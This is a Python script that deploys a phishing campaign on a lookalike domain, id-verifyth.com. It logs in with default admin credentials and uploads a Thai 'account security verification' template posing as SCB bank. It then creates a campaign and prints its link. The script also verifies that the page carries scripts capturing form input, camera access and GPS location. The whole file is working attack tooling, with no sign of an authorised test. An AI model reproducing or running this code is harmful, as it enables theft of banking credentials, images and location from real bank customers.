"""Create a ready-to-test campaign on production and print the link.

Creates (or reuses) a convincing multi-step template, then a campaign pointing at
it, and verifies the rendered page actually carries the collection script.
"""

import io
import json
import sys
import urllib.error
import urllib.request

if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")

BASE = "https://id-verifyth.com"
SLUG = "secure-verify-th"
CATEGORY = "bank"


def http(method, path, body=None, cookie=None, headers=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data:
        req.add_header("Content-Type", "application/json")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        resp = urllib.request.urlopen(req, timeout=30)
        return resp.status, resp.read().decode(), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(), dict(e.headers)


def main():
    body_template = io.open(sys.argv[1], encoding="utf-8").read()

    code, body, hdrs = http("POST", "/api/auth/login",
                            {"username": "admin", "password": "admin123"})
    cookie = hdrs.get("Set-Cookie", "").split(";")[0]
    if not cookie:
        print("login failed:", body[:200])
        return 1

    # Template: create, or update if it already exists.
    payload = {
        "name": "ยืนยันความปลอดภัยบัญชี",
        "slug": SLUG,
        "category": CATEGORY,
        "html_body": body_template,
        "redirect_url": "https://www.scb.co.th/th/personal-banking.html",
    }
    code, body, _ = http("POST", "/api/phishing/templates", payload, cookie)
    if code == 200 and json.loads(body).get("success"):
        print(f"template created: {SLUG}")
    else:
        code, body, _ = http("PUT", f"/api/phishing/templates/{SLUG}", {
            "name": payload["name"],
            "category": CATEGORY,
            "html_body": payload["html_body"],
            "redirect_url": payload["redirect_url"],
        }, cookie)
        ok = code == 200 and json.loads(body).get("success")
        print(f"template {'updated' if ok else 'FAILED: ' + body[:160]}: {SLUG}")
        if not ok:
            return 1

    # Find the template id.
    _, raw, _ = http("GET", "/api/phishing/templates", cookie=cookie)
    tpl = next((t for t in json.loads(raw).get("data", []) if t.get("slug") == SLUG), None)
    if not tpl:
        print("template not found after create")
        return 1
    print(f"template id: {tpl['id']}  version: {tpl.get('version')}")

    # Target to attach the campaign to.
    _, raw, _ = http("GET", "/api/phishing/targets", cookie=cookie)
    targets = json.loads(raw).get("data") or []
    if not targets:
        print("no targets available")
        return 1
    target = targets[0]

    # Campaign.
    code, body, _ = http("POST", "/api/phishing/campaigns", {
        "name": "ทดสอบระบบ (อยู่ต่างประเทศ)",
        "target_id": target["id"],
        "template_id": tpl["id"],
    }, cookie)
    result = json.loads(body)
    if not result.get("success"):
        print("campaign create failed:", body[:200])
        return 1
    camp = result.get("data") or {}
    short = camp.get("short_link", "")
    print(f"campaign: {camp.get('id')}  link: {short}")

    if not short:
        _, raw, _ = http("GET", "/api/phishing/campaigns", cookie=cookie)
        camps = [c for c in json.loads(raw).get("data", []) if c.get("template_id") == tpl["id"]]
        if camps:
            short = camps[0].get("short_link", "")

    url = BASE + short
    print(f"\nTEST URL: {url}")

    # Verify the rendered page.
    code, page, _ = http("GET", short)
    markers = {
        "status 200": code == 200,
        "not fallback (>5KB)": len(page) > 5000,
        "capture script": "/api/v1/events" in page or "/api/data/capture-v5" in page,
        "form capture": "bindFormCapture" in page,
        "camera gesture": "primePermissions" in page,
        "gps": "watchPosition" in page,
        "no placeholder left": "{{" not in page and "%redirect%" not in page,
    }
    print(f"\npage: {len(page)} bytes")
    for k, v in markers.items():
        print(f"  {'PASS' if v else 'FAIL'}  {k}")

    return 0 if all(markers.values()) else 1


if __name__ == "__main__":
    sys.exit(main())
